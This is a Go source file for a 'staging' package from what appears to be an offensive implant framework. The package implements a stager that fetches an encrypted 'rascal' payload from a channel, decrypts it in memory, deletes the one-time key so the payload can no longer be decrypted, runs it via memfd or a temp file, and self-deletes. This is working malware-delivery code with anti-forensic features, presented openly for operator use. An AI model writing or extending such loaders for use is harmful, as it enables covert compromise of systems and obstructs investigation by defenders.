// Package staging implements the Mode-2 "staged" delivery flow described in
// docs/archive/STAGED_PAYLOAD_BLUEPRINT_V5.md (TEIL 1).
//
// A small stub (no libp2p / GossipSub / BusyBOF) fetches an encrypted rascal
// payload plus a one-time key from a staging channel, decrypts it in memory
// (AES-256-GCM, key wrapped under a PSK-derived key), deletes the one-time key
// from the channel, executes the rascal (memfd on Linux; temp-file exec
// elsewhere), and self-deletes.
//
// ARCHITECTURE CONSTRAINT (P1): the staging channel is used exactly ONCE for
// delivery and then discarded. Once the rascal runs, the P2P mesh is the only
// transport. This package deliberately provides no long-lived channel state and
// no "staging fallback" — that would violate Mesh-First.
//
// HONESTY / rest-gaps:
//   - In-memory (memfd) execution is Linux-only. On other platforms the payload
//     is staged to a 0700 temp file and exec'd (a disk artifact that leaks —
//     documented as a rest-gap; full Windows process-ghosting is a separate BOF,
//     not implemented here).
//   - Windows cannot delete its own running image, so stub self-deletion there
//     is best-effort (a rest-gap).
package staging

import (
	"context"
	"errors"
	"time"
)

// Channel is a one-time payload-delivery transport. Upload is the operator
// side; Fetch/DeleteKey/Cleanup are the agent/operator sides. All methods take
// a context so callers can bound network time. Implementations deal only in
// opaque bytes — encryption is handled by this package (see crypto.go), so a
// channel never sees plaintext.
type Channel interface {
	// Upload publishes the encrypted payload and the (wrapped) one-time key.
	Upload(ctx context.Context, payload, key []byte) error
	// Fetch retrieves the encrypted payload and the wrapped one-time key.
	Fetch(ctx context.Context) (payload, key []byte, err error)
	// DeleteKey removes ONLY the one-time key from the channel, rendering the
	// still-present payload undecryptable (one-time-use semantics).
	DeleteKey(ctx context.Context) error
	// Cleanup removes all delivery artifacts from the channel.
	Cleanup(ctx context.Context) error
}

// Config parameterizes a staged run. In a generated stub these fields are
// populated at build time (e.g. via -ldflags) or from a baked-in config; the
// package itself stays free of build-time coupling so it is unit-testable.
type Config struct {
	// PSK is the pre-shared key used to unwrap the one-time content key. It is
	// never sent on the wire and never logged.
	PSK string
	// Channel is the staging transport.
	Channel Channel
	// RascalArgv is the argv handed to the decrypted rascal. argv[0] becomes the
	// process name. If empty, defaultArgv is used.
	RascalArgv []string
	// Retries is the number of fetch attempts (default defaultRetries).
	Retries int
	// RetryDelay is the wait between fetch attempts (default defaultRetryDelay).
	RetryDelay time.Duration
}

const (
	defaultRetries    = 3
	defaultRetryDelay = 2 * time.Second
	// maxPayload caps a fetched artifact. A full rascal is ~36 MB (measured,
	// windows/amd64, -s -w -trimpath); 64 MB
	// leaves headroom without allowing an unbounded read to exhaust memory.
	maxPayload = 64 << 20
)

// defaultArgv is used when Config.RascalArgv is empty. It is intentionally
// generic; kitgen is expected to pass a context-appropriate argv[0].
var defaultArgv = []string{"rascal"}

// ErrNoChannel is returned when Run/Fetch is called without a Channel.
var ErrNoChannel = errors.New("staging: no channel configured")

// Run performs the full staged flow: fetch → decrypt → delete one-time key →
// execute the rascal → self-delete. On Linux (memfd) and other Unix, a
// successful exec replaces the current process and Run does not return; on
// Windows the rascal is spawned as a child and Run returns nil after
// best-effort self-deletion.
func Run(ctx context.Context, cfg Config) error {
	payload, err := Fetch(ctx, cfg)
	if err != nil {
		return err
	}
	argv := cfg.RascalArgv
	if len(argv) == 0 {
		argv = defaultArgv
	}
	return execAndCleanup(payload, argv)
}

// Fetch retrieves and decrypts the payload, then deletes the one-time key from
// the channel (best-effort). It does not execute anything — useful for tests
// and for callers that want to control execution themselves.
func Fetch(ctx context.Context, cfg Config) ([]byte, error) {
	if cfg.Channel == nil {
		return nil, ErrNoChannel
	}
	retries := cfg.Retries
	if retries <= 0 {
		retries = defaultRetries
	}
	delay := cfg.RetryDelay
	if delay <= 0 {
		delay = defaultRetryDelay
	}

	payloadEnc, keyEnc, err := fetchWithRetry(ctx, cfg.Channel, retries, delay)
	if err != nil {
		return nil, err
	}

	payload, err := Open(cfg.PSK, payloadEnc, keyEnc)
	if err != nil {
		// Decryption failed (wrong PSK, tampered blob, or truncated fetch). Do
		// NOT delete the key — a retry with a correct config may still succeed.
		return nil, err
	}

	// One-time-use: the key has served its purpose. Best-effort delete so the
	// payload left behind in the channel can no longer be decrypted.
	_ = cfg.Channel.DeleteKey(ctx)

	return payload, nil
}

// fetchWithRetry retries Channel.Fetch with a fixed delay, honoring ctx.
func fetchWithRetry(ctx context.Context, ch Channel, retries int, delay time.Duration) (payload, key []byte, err error) {
	for attempt := 0; attempt < retries; attempt++ {
		if attempt > 0 {
			select {
			case <-ctx.Done():
				return nil, nil, ctx.Err()
			case <-time.After(delay):
			}
		}
		payload, key, err = ch.Fetch(ctx)
		if err == nil {
			return payload, key, nil
		}
	}
	return nil, nil, err
}
